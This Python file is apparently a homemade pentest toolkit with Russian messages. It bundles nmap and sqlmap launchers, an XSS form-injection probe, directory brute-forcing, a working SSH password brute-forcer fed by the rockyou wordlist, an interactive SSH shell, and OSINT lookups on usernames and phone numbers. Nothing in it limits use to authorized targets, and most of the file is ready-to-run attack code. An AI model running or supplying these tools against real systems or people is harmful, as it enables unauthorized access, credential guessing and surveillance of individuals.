import subprocess
import sys
from datetime import datetime
import paramiko
import whois
import requests
from bs4 import BeautifulSoup

usernames_file = 'rockyou.txt'
passwords_file = 'rockyou.txt'

def nmap_search_start(ip,ports,argument):
    command = ['Nmap/nmap.exe', ip]

    if ports.lower() == 'all':
        command.append('-p-')
    elif ports:
        command.extend(['-p', ports])
    if argument:
        command.append(argument)
    subprocess.run(command)
def sql_search_start(url):
    command = [
        sys.executable,
        r"sqlmap.py",
        "-u", url,
        "--level", "3",
        "--risk", "3",
        "--batch",
        "--crawl=2",
    ]

    subprocess.run(command)
def xss_search_start(url):

    js_script = "<Script>alert('XSS_TEST')</Script>"

    try:
        response = requests.get(url)
        soup = BeautifulSoup(response.content, "html.parser")
    except requests.RequestException as e:
        print(f"[!] Ошибка при запросе: {e}")
        return False

    forms = soup.find_all("form")
    print(f"[+] Найдено форм: {len(forms)}")

    for form in forms:
        action = form.get("action") or url
        method = (form.get("method") or "get").lower()

        inputs = []
        for field in form.find_all("input"):
            field_type = field.get("type", "text")
            if field_type in ("text", "search") and field.get("name"):
                inputs.append({
                    "name": field.get("name"),
                    "value": js_script
                })

        if not inputs:
            continue
        for inp in inputs:
            payload = {inp["name"]: inp["value"]}

            try:
                if method == "post":
                    resp = requests.post(action, data=payload, timeout=10)
                else:
                    resp = requests.get(action, params=payload, timeout=10)

                if js_script in resp.text:
                    print(f"[+] XSS обнаружена в форме: action={action}, поле={inp['name']}")
            except requests.RequestException as e:
                print(f"[!] Ошибка отправки формы: {e}")
def lfi_search_start():
    command = [
        sys.executable,
        r"lfi_test.py"

    ]

    subprocess.run(command)
def whois_search_start(url):
    try:

        data = whois.whois(url)

        with open('whois_search_log.txt','w') as f:
            f.write(str(data))
            print('Вывод был сохранен в whois_search_log.txt')
        print(data)

    except Exception as e:
        print(f'Ошибка: {e}')
def dirsearch_search_start(url):
    command = [f"python -m dirsearch -u {url}"]
    subprocess.run(command)
def ssh_bruteforce_start(ip,port=22):


    if usernames_file:
        try:
            with open(usernames_file, 'r', encoding='utf-8') as f:
                usernames = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            print(f"[!] Файл {usernames_file} не найден. ")


    if passwords_file:
        try:
            with open(passwords_file, 'r', encoding='utf-8') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            print(f"[!] Файл {passwords_file} не найден.")


    log_file = f'ssh_brute_{ip}_{datetime.now().strftime("%Y-%m-%d_%H-%M-%S")}.log'

    print(f"\n[*] Цель: {ip}:{port}")
    print(f"[*] Логинов: {len(usernames)}")
    print(f"[*] Паролей: {len(passwords)}")
    print(f"[*] Комбинаций: {len(usernames) * len(passwords)}")
    print(f"[*] Лог: {log_file}")
    print(f"[*] Начинаем...\n")

    found = 0
    attempts = 0
    total = len(usernames) * len(passwords)

    with open(log_file, 'w', encoding='utf-8') as log:
        log.write(f"# SSH Bruteforce\n")
        log.write(f"# Target: {ip}:{port}\n")
        log.write(f"# Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        log.write(f"# Usernames: {len(usernames)}\n")
        log.write(f"# Passwords: {len(passwords)}\n")
        log.write(f"# {'=' * 60}\n\n")

        for username in usernames:
            for password in passwords:
                attempts += 1
                try:
                    client = paramiko.SSHClient()
                    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    client.connect(
                        hostname=ip,
                        port=int(port),
                        username=username,
                        password=password,
                        timeout=5,
                        banner_timeout=5,
                        auth_timeout=5,
                    )
                    client.close()

                    found += 1
                    line = f"[+] FOUND: {username}:{password}"
                    print(line)
                    log.write(line + '\n')
                    log.flush()

                except paramiko.AuthenticationException:
                    if attempts % 10 == 0:
                        progress = (attempts / total) * 100
                        print(f"[*] Progress: {attempts}/{total} ({progress:.1f}%)")
                except paramiko.SSHException as e:
                    print(f"[!] SSH ошибка: {e}")
                    break
                except Exception as e:
                    print(f"[!] Ошибка: {e}")

        log.write(f"\n{'=' * 60}\n")
        log.write(f"# Found: {found}\n")
        log.write(f"# Attempts: {attempts}\n")
        log.write(f"{'=' * 60}\n")

    print(f"\n[*] Найдено: {found}")
    print(f"[*] Попыток: {attempts}")
    print(f"[*] Лог: {log_file}")
def ssh_connect_using_password_start(ip,login,password,port=22):
    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(
            hostname=ip,
            port=int(port),
            username=login,
            password=password,
            timeout=10,
        )

        print(f"[+] Подключено к {ip}:{port} как {login}")

        channel = client.invoke_shell()
        while True:
            command = input("$ ")
            if command.lower() in ('exit', 'quit'):
                break
            channel.send(command + '\n')
            import time
            time.sleep(0.5)
            while channel.recv_ready():
                print(channel.recv(4096).decode('utf-8', errors='ignore'), end='')

        client.close()
    except paramiko.AuthenticationException:
        print("[!] Ошибка аутентификации")
    except paramiko.SSHException as e:
        print(f"[!] SSH ошибка: {e}")
    except Exception as e:
        print(f"[!] Ошибка: {e}")
def maigret_search_start(username):
    maigret_exe_patch = r"Maigret.exe"
    subprocess.run([maigret_exe_patch, username])
def phone_search_start(phone):
    if not phone.startswith('+') or not phone[1:].isdigit():
        print(" Invalid format. Use E.164: +<country_code><number>, e.g. +79991234567")
        return
    cmd_str = f'phoneinfoga.exe scan -n "{phone}" > "output_phoneInfoga.txt" 2>&1'
    print("successfully output -> output_phoneInfoga.txt")
    try:
        subprocess.run(cmd_str, shell=True, timeout=120)
    except subprocess.TimeoutExpired:
        print("❌ Command timed out (took too long)")
    except Exception as e:
        print(f"❌ Unexpected error: {e}")